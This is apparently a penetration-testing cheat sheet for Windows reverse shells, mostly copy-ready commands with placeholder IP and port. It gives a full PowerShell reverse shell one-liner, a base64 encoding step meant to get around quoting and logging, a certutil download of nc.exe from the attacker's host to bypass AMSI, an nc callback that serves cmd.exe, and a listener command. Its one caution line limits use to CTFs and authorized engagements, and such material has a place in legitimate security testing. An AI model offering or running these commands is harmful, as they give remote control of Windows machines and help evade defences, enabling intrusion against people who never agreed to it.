# PowerShell Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

The default for Windows targets. Keep the plain version for quick paste and the base64 version for when quoting or basic logging gets in the way.

## Usage
Fill in your IP and port, then run the plain one-liner in a PowerShell session on the target.

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('IP',PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

## Base64 variant
PowerShell expects UTF-16LE before base64, so encode the script on your Linux box like this.

```bash
echo -n '<paste the one-liner from above>' | iconv -t UTF-16LE | base64 -w0
```

Run the output on the target.

```powershell
powershell -nop -e <BASE64_HERE>
```

## Dropping a binary instead
If AMSI blocks the one-liner, stage `nc.exe` with certutil and shell out with that.

```cmd
certutil -urlcache -split -f http://IP:PORT/nc.exe nc.exe
nc.exe IP PORT -e cmd.exe
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Windows shells do not take the Python TTY trick. If you need a stable interactive session, catch the callback with Meterpreter or move to an evil-winrm or RDP foothold once you have creds.
